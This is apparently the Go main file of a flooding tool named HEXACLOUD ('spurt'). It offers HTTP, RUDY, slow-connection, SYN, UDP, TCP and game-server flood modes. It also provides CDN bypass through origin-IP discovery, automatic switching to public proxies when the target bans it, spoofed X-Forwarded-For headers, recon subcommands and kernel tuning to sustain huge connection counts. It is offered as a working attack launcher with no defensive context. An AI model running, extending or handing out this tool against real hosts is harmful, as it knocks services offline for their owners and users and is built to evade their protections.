package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/signal"
	"strings"
	"sync"
	"syscall"
	"time"
)

var _ = sync.Mutex{}

func human(n uint64) string {
	f := float64(n)
	for _, s := range []string{"B", "KB", "MB", "GB"} {
		if f < 1024 {
			return fmt.Sprintf("%.0f%s", f, s)
		}
		f /= 1024
	}
	return fmt.Sprintf("%.0fTB", f)
}

func tune() {
	var rl syscall.Rlimit
	rl.Cur, rl.Max = 1<<20, 1<<20
	syscall.Setrlimit(syscall.RLIMIT_NOFILE, &rl)
	if os.Geteuid() != 0 {
		return
	}
	for _, kv := range [][2]string{
		{"net.ipv4.ip_local_port_range", "1024 65535"},
		{"net.ipv4.tcp_tw_reuse", "1"},
		{"net.core.somaxconn", "65535"},
		{"net.ipv4.tcp_max_syn_backlog", "65535"},
		{"net.ipv4.tcp_fin_timeout", "15"},
	} {
		f, err := os.OpenFile("/proc/sys/"+strings.ReplaceAll(kv[0], ".", "/"), os.O_WRONLY, 0)
		if err == nil {
			f.WriteString(kv[1])
			f.Close()
		}
	}
}

func publicIP() string {
	c := &http.Client{Timeout: 5 * time.Second}
	r, err := c.Get("https://ipinfo.io/ip")
	if err != nil {
		return ""
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(r.Body, 64))
	return strings.TrimSpace(string(b))
}

func banner() {
	fmt.Println(cyan + logo + reset)
	fmt.Printf("%sHEXACLOUD %s%s\n", bold, purple, version)
}

type multi []string

func (m *multi) String() string { return strings.Join(*m, ",") }
func (m *multi) Set(v string) error {
	*m = append(*m, v)
	return nil
}

func main() {
	tune()
	args := os.Args[1:]

	if len(args) > 0 {
		switch args[0] {
		case "recon":
			if len(args) < 2 {
				fmt.Println("usage: ./spurt recon <host>")
				return
			}
			recon(context.Background(), args[1], func(s string) { fmt.Println(s) })
			return
		case "origin":
			if len(args) < 2 {
				fmt.Println("usage: ./spurt origin <host>")
				return
			}
			findOrigin(args[1], func(s string) { fmt.Println(s) })
			return
		case "gui":
			runUI()
			return
		case "web":
			token := newToken()
			host := publicIP()
			if host == "" {
				host = "localhost"
			}
			fmt.Printf("\n%s  GUI:  http://%s%s/?t=%s%s\n", green, host, defaultWeb, token, reset)
			serveWeb(defaultWeb, token)
			return
		}
	}

	var j Job
	var mode, dur, to, hold, rate, mbps, pathFile, proxyFile, web, originIP string
	var urls multi
	flag.Var(&urls, "url", "target URL (repeatable)")
	flag.StringVar(&mode, "mode", "http", "http|node|rudy|pipeline|range|mc|bedrock|tcp|udp|syn|slow")
	flag.IntVar(&j.Port, "port", 0, "port override")
	flag.IntVar(&j.Threads, "threads", 500, "workers")
	flag.StringVar(&dur, "duration", "60s", "run time")
	flag.StringVar(&to, "timeout", "3s", "request timeout")
	flag.StringVar(&hold, "hold", "60s", "conn hold for slow/rudy")
	flag.StringVar(&rate, "rate", "0", "req/s cap")
	flag.StringVar(&mbps, "max-mbps", "0", "bandwidth cap")
	flag.StringVar(&pathFile, "paths", "", "path wordlist")
	flag.StringVar(&proxyFile, "proxies", "", "proxy list")
	flag.StringVar(&j.Body, "body", "", "request body")
	flag.StringVar(&originIP, "origin-ip", "", "origin IP (CDN bypass)")
	flag.StringVar(&j.HostHeader, "host-header", "", "Host header override")
	flag.StringVar(&web, "web", defaultWeb, "dashboard bind address")
	flag.BoolVar(&j.AutoProxy, "auto-proxies", false, "fetch public proxies")
	flag.BoolVar(&j.Adaptive, "adaptive", false, "auto-scale workers on errors")
	flag.BoolVar(&j.HTTP2, "http2", false, "HTTP/2")
	flag.BoolVar(&j.NoKeep, "no-keepalive", false, "new conn per request")
	flag.BoolVar(&j.Insecure, "insecure", false, "skip TLS verify")
	flag.BoolVar(&j.XFF, "xff", true, "random X-Forwarded-For")
	flag.IntVar(&j.BanThresh, "ban-threshold", 5, "bans/s to switch to proxies")
	flag.Parse()

	if len(urls) == 0 {
		webSet := false
		flag.Visit(func(f *flag.Flag) {
			if f.Name == "web" {
				webSet = true
			}
		})
		if !webSet {
			runUI()
			return
		}
		banner()
		token := newToken()
		host := publicIP()
		if host == "" {
			host = "localhost"
		}
		fmt.Printf("\n%s  GUI:  http://%s%s/?t=%s%s\n", green, host, web, token, reset)
		if web == defaultWeb {
			fmt.Printf("%s  firewall: ufw allow 8080%s\n", grey, reset)
		}
		fmt.Printf("%s  Ctrl+C to stop%s\n\n", grey, reset)
		serveWeb(web, token)
		return
	}

	for i, u := range urls {
		if !strings.Contains(u, "://") {
			urls[i] = "http://" + u
		}
	}
	j.Targets = urls
	j.Mode = mode
	j.OriginIP = originIP
	if j.OriginIP != "" && j.HostHeader == "" {
		j.HostHeader = hostOf(urls[0])
	}
	if d, err := time.ParseDuration(dur); err == nil {
		j.Duration = d
	}
	if d, err := time.ParseDuration(to); err == nil {
		j.Timeout = d
	}
	if d, err := time.ParseDuration(hold); err == nil {
		j.Hold = d
	}
	fmt.Sscanf(rate, "%g", &j.Rate)
	fmt.Sscanf(mbps, "%g", &j.MaxMbps)
	j.Paths = readFile(pathFile)
	j.Proxies = readFile(proxyFile)
	if j.Port == 0 {
		if m, ok := modeIndex[j.Mode]; ok {
			j.Port = modeList[m].port
		} else {
			j.Port = 80
		}
	}

	banner()
	fmt.Printf("%s  %s  mode=%s  workers=%d  port=%d\n\n", purple, strings.Join(urls, ","), j.Mode, j.Threads, j.Port)

	r := NewRunner(j)
	r.Start()

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	ctx := context.Background()
	if j.Duration > 0 {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, j.Duration)
		defer cancel()
	}
	t := time.NewTicker(time.Second)
	defer t.Stop()
loop:
	for {
		select {
		case <-sig:
			break loop
		case <-ctx.Done():
			break loop
		case <-t.C:
			s := r.Snap()
			fmt.Printf("%s %.1fs %d req/s ok=%d err=%d to=%d ban=%d 2xx=%d 5xx=%d%s\n",
				clr+cyan, s.Elapsed.Seconds(), s.Sent, s.OK, s.Errs, s.Timeouts, s.Bans,
				s.Codes[2], s.Codes[5], reset)
		}
	}
	r.Stop()
	s := r.Snap()
	fmt.Printf("\n%s done: %d sent, %d ok, %d err, %d bans, %s%s\n", yellow, s.Sent, s.OK, s.Errs, s.Bans, human(s.Bytes), reset)
}
